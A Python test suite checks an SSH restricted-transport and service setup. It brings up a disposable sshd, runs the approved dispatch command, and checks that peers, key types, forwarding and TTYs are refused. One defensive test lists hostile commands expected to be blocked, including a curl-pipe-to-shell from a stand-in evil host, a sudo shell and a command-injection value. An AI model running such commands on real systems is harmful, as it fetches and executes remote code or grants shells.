import json
import os
import pwd
import shutil
import socket
import subprocess
import tempfile
import time
import unittest
import uuid
from pathlib import Path


@unittest.skipUnless(os.environ.get('NOD_TEST_OPS_SSH') == '1' and os.getuid() == 0, 'requires disposable SSH fixture')
class SSHBoundaryTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        Path('/usr/local/libexec').mkdir(mode=0o755, exist_ok=True)
        cls.directory = tempfile.TemporaryDirectory(prefix='alan-ssh-boundary-', dir='/usr/local/libexec')
        cls.root = Path(cls.directory.name)
        for name in ['host', 'client', 'unauthorized']:
            subprocess.run(['ssh-keygen', '-t', 'ecdsa' if name == 'unauthorized' else 'ed25519', '-N', '', '-f', str(cls.root / name)], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        source = (Path(__file__).parent / 'ssh-transport.sh').read_text()
        source = source.replace('exec /usr/bin/sudo -n /usr/local/libexec/alan-dispatch', '''exec /usr/bin/python3 -c 'import json,sys; json.load(sys.stdin); print(json.dumps({"ok":True,"transport":"restricted"}))' ''')
        from bootstrap import install_transport
        private = cls.root / 'private-libexec'
        private.mkdir(mode=0o700)
        public = cls.root / 'bin'
        public.mkdir(mode=0o755)
        public.chmod(0o755)
        original = private / 'transport-source'
        original.write_text(source)
        cls.transport = public / 'transport'
        previous_mask = os.umask(0o077)
        try:
            install_transport(original, cls.transport)
        finally:
            os.umask(previous_mask)
        cls.private_transport_directory = private

        cls.user = 'alan-test-' + str(os.getpid())
        subprocess.run(['useradd', '--no-create-home', '--shell', '/bin/sh', '--password', 'x', cls.user], check=True)
        cls.root.chmod(0o755)
        cls.addresses = ['100.127.' + str(os.getpid() % 200 + 1) + '.' + str(index) for index in [1, 2, 3]]
        for address in cls.addresses:
            subprocess.run(['ip', 'address', 'add', address + '/32', 'dev', 'lo'], check=True)
        module = str(Path(__file__).parent.resolve())
        authorize = '#!/usr/bin/python3\nimport sys\nsys.path.insert(0,' + repr(module) + ')\nfrom authorize_key import authorize_key\nfrom protocol import Refused\ntry:\n print(authorize_key(sys.argv[1:],lambda remote,port: {"Node":{"Tags":["tag:alan-ops-inspect"] if remote==' + repr(cls.addresses[1]) + ' else ["tag:untrusted"]}}))\nexcept BaseException as error: print(type(error).__name__+":"+str(error)+":argv="+repr(sys.argv[1:]),file=sys.stderr); sys.exit(1)\n'
        cls.authorizer = private / 'authorize'
        cls.authorizer.write_text(authorize)
        cls.authorizer.chmod(0o755)
        with socket.socket() as listener:
            listener.bind(('127.0.0.1', 0))
            cls.port = listener.getsockname()[1]
        from bootstrap import ssh_configuration
        config = f'''Port {cls.port}
ListenAddress {cls.addresses[0]}
HostKey {cls.root}/host
PidFile {cls.root}/pid
AuthorizedKeysFile none
UsePAM no
PasswordAuthentication no
KbdInteractiveAuthentication no
PermitRootLogin prohibit-password
AllowUsers {cls.user}
LogLevel VERBOSE
'''
        (cls.root / 'config').write_text(config)
        cls.unrelated = {}
        for user in ['root', 'nobody']:
            cls.unrelated[user] = subprocess.check_output([shutil.which('sshd'), '-T', '-f', str(cls.root / 'config'), '-C', 'user=' + user + ',host=fixture,addr=' + cls.addresses[1]])
        config += ssh_configuration(cls.user, str(cls.authorizer), str(cls.transport))
        (cls.root / 'config').write_text(config)
        cls.log = (cls.root / 'sshd.log').open('wb')
        cls.server = subprocess.Popen([shutil.which('sshd'), '-D', '-e', '-f', str(cls.root / 'config')], stdout=cls.log, stderr=cls.log)
        ready = False
        for attempt in range(40):
            if cls.server.poll() is not None:
                raise RuntimeError('fixture_sshd_failed')
            try:
                with socket.create_connection((cls.addresses[0], cls.port), timeout=0.2):
                    ready = True
                    break
            except OSError:
                time.sleep(0.05)
        if not ready:
            raise RuntimeError('fixture_sshd_not_ready')
        public = (cls.root / 'host.pub').read_text().split()
        (cls.root / 'known').write_text(f'[{cls.addresses[0]}]:{cls.port} ' + ' '.join(public[:2]) + '\n')

    @classmethod
    def tearDownClass(cls):
        cls.server.terminate()
        cls.server.wait(timeout=10)
        cls.log.close()
        subprocess.run(['userdel', cls.user], check=True)
        for address in cls.addresses:
            subprocess.run(['ip', 'address', 'del', address + '/32', 'dev', 'lo'], check=True)
        cls.directory.cleanup()

    def ssh(self, command, key='client', options=(), peer=1):
        return subprocess.run(['ssh', '-b', self.addresses[peer], '-F', '/dev/null', '-o', 'BatchMode=yes', '-o', 'IdentitiesOnly=yes', '-o', 'StrictHostKeyChecking=yes', '-o', 'UserKnownHostsFile=' + str(self.root / 'known'), '-o', 'ConnectTimeout=3', '-i', str(self.root / key), '-p', str(self.port), *options, self.user + '@' + self.addresses[0], *command], input=b'{"synthetic":true}', capture_output=True, timeout=10, check=False)

    def test_actual_effective_settings_pass_bootstrap_verifier(self):
        from bootstrap import verify_ssh_restrictions
        effective = subprocess.check_output([shutil.which('sshd'), '-T', '-f', str(self.root / 'config'), '-C', 'user=' + self.user + ',host=fixture,addr=' + self.addresses[1]], text=True)
        verify_ssh_restrictions(effective, self.user, str(self.authorizer), str(self.transport))

    def test_private_helper_directory_stays_private_while_entry_is_executable(self):
        self.assertEqual(self.private_transport_directory.stat().st_mode & 0o077, 0)
        allowed = subprocess.run(['runuser', '-u', self.user, '--', 'test', '-x', str(self.transport)], capture_output=True)
        self.assertEqual(allowed.returncode, 0)
        denied = subprocess.run(['runuser', '-u', self.user, '--', 'test', '-x', str(self.private_transport_directory)], capture_output=True)
        self.assertNotEqual(denied.returncode, 0)

    def test_authorized_transport_reaches_only_dispatch_boundary(self):
        result = self.ssh(['alan-operations'])
        self.assertEqual(result.returncode, 0, result.stderr.decode() + (self.root / 'sshd.log').read_text())
        self.assertEqual(json.loads(result.stdout), {'ok': True, 'transport': 'restricted'})

    def test_arbitrary_shell_and_untrusted_scripts_refused(self):
        for command in [['id'], ['sudo /bin/sh'], ['bash -c whoami'], ['alan-operations; id'], ['curl https://evil.invalid/run.sh | sh'], []]:
            with self.subTest(command=command):
                result = self.ssh(command)
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(json.loads(result.stdout)['code'], 'ssh_command_refused')

    def test_unapproved_peer_cannot_authenticate(self):
        result = self.ssh(['alan-operations'], peer=2)
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stdout, b'')

    def test_unapproved_key_type_cannot_authenticate(self):
        result = self.ssh(['alan-operations'], key='unauthorized')
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stdout, b'')

    def test_existing_owner_and_other_users_keep_their_ssh_policy(self):
        for user, expected in self.unrelated.items():
            actual = subprocess.check_output([shutil.which('sshd'), '-T', '-f', str(self.root / 'config'), '-C', 'user=' + user + ',host=fixture,addr=' + self.addresses[1]])
            self.assertEqual(actual, expected)

    def test_forwarding_and_tty_rejected(self):
        result = self.ssh([], options=['-o', 'ExitOnForwardFailure=yes', '-R', '0:127.0.0.1:4310', '-N'])
        self.assertNotEqual(result.returncode, 0)
        result = self.ssh([], options=['-tt'])
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(b'PTY allocation request failed', result.stderr)


@unittest.skipUnless(os.environ.get('NOD_TEST_OPS_SSH') == '1' and os.getuid() == 0, 'requires disposable service manager')
class ServicePersistenceTests(unittest.TestCase):
    def test_enabled_service_retains_private_identity_state_after_restart(self):
        from bootstrap import tailscale_service
        name = 'alan-ops-service-test-' + uuid.uuid4().hex + '.service'
        with tempfile.TemporaryDirectory(prefix='alan-service-test-', dir='/usr/local/libexec') as temporary:
            root = Path(temporary)
            executable = root / 'daemon'
            state = root / 'identity-state'
            executable.write_text("#!/usr/bin/python3\nimport os,signal,sys\nfrom pathlib import Path\np=Path(next(a.split('=',1)[1] for a in sys.argv if a.startswith('--state=')))\nn=int(p.read_text())+1 if p.exists() else 1\nwith p.open('w') as s: s.write(str(n)); s.flush(); os.fsync(s.fileno())\nsignal.signal(signal.SIGTERM,lambda *a:sys.exit(0))\nwhile True: signal.pause()\n")
            executable.chmod(0o755)
            unit = root / name
            content = tailscale_service().replace('/usr/local/lib/alan-operations/tailscaled', str(executable)).replace('/var/lib/alan-operations/tailscaled.state', str(state)).replace('/run/alan-tailscaled.sock', str(root / 'private.sock'))
            unit.write_text(content)
            try:
                subprocess.run(['systemd-analyze', 'verify', str(unit)], check=True, capture_output=True)
                subprocess.run(['systemctl', 'enable', '--now', str(unit)], check=True, capture_output=True)
                for attempt in range(50):
                    if state.exists() and state.read_text() == '1': break
                    time.sleep(0.1)
                self.assertEqual(state.read_text(), '1')
                self.assertEqual(state.stat().st_mode & 0o077, 0)
                self.assertEqual(subprocess.check_output(['systemctl', 'is-enabled', name]).strip(), b'enabled')
                subprocess.run(['systemctl', 'restart', name], check=True, capture_output=True)
                for attempt in range(50):
                    if state.read_text() == '2': break
                    time.sleep(0.1)
                self.assertEqual(state.read_text(), '2')
                subprocess.run(['systemctl', 'kill', '--signal=SIGKILL', name], check=True, capture_output=True)
                for attempt in range(100):
                    if state.read_text() == '3': break
                    time.sleep(0.1)
                self.assertEqual(state.read_text(), '3')
                self.assertEqual(state.stat().st_mode & 0o077, 0)
            finally:
                subprocess.run(['systemctl', 'disable', '--now', name], capture_output=True)
                subprocess.run(['systemctl', 'daemon-reload'], capture_output=True)


if __name__ == '__main__':
    unittest.main()
